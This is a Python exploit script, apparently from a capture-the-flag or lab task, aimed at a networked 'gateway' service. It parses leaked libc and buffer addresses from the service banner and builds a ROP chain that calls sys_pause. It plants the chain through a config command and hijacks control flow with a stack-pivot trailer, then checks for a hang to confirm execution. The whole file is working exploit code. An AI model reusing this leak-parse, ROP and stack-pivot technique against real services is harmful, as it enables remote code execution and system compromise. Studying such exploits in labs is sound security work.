import socket
import struct
import re
import json
import time

def get_target():
    with open('metadata.json') as f:
        d = json.load(f)
    entry = d.get('instance_info', {}).get('active_instance')
    parts = entry.split()
    return parts[1], int(parts[2])

def recv_until(s, delim):
    buf = b""
    while delim not in buf:
        chunk = s.recv(1)
        if not chunk: break
        buf += chunk
    return buf

def p64(val):
    return struct.pack('<Q', val)

def test_pause():
    host, port = get_target()
    s = socket.socket()
    s.settimeout(5.0)
    s.connect((host, port))

    banner = recv_until(s, b'gateway> ').decode('latin1')
    m_sys = re.search(r'libc\.system @ (0x[0-9a-fA-F]+)', banner)
    m_blob = re.search(r'operator_blob @ (0x[0-9a-fA-F]+)', banner)
    system_addr = int(m_sys.group(1), 16)
    blob_addr = int(m_blob.group(1), 16)
    libc_base = system_addr - 0x50d70

    pop_rax = libc_base + 0x45eb0
    syscall_ret = libc_base + 0x91316
    leave_ret = libc_base + 0x4da83

    blob_data = bytearray(512)
    fake_rbp = blob_addr + 0x40
    # rop: sys_pause() -> rax = 34, syscall
    rop = [
        blob_addr + 0x180,  # dummy rbp
        pop_rax,
        34,                 # sys_pause
        syscall_ret,
    ]
    rop_bytes = b"".join(p64(x) for x in rop)
    blob_data[0x40:0x40+len(rop_bytes)] = rop_bytes

    s.sendall(b'config\n')
    recv_until(s, b'config> length (1..512): ')
    s.sendall(b'512\n')
    recv_until(s, b'raw bytes:\n')
    s.sendall(bytes(blob_data))
    recv_until(s, b'gateway> ')

    s.sendall(b'ping\n')
    recv_until(s, b'diagnostic message (line): ')
    s.sendall(b'probe\n')
    recv_until(s, b'send 24-byte diagnostic trailer:\n')

    trailer = p64(fake_rbp) + p64(leave_ret) + p64(0)
    s.sendall(trailer)

    recv_until(s, b'pipeline flushed.\n')
    print("[*] Sent sys_pause ROP! Waiting to see if connection hangs...")
    t0 = time.time()
    try:
        res = s.recv(1024)
        print(f"[*] Closed after {time.time()-t0:.3f}s: {repr(res)}")
    except socket.timeout:
        print(f"[!] SUCCESS! TIMED OUT after {time.time()-t0:.3f}s! sys_pause EXECUTED!")
    s.close()

if __name__ == '__main__':
    test_pause()
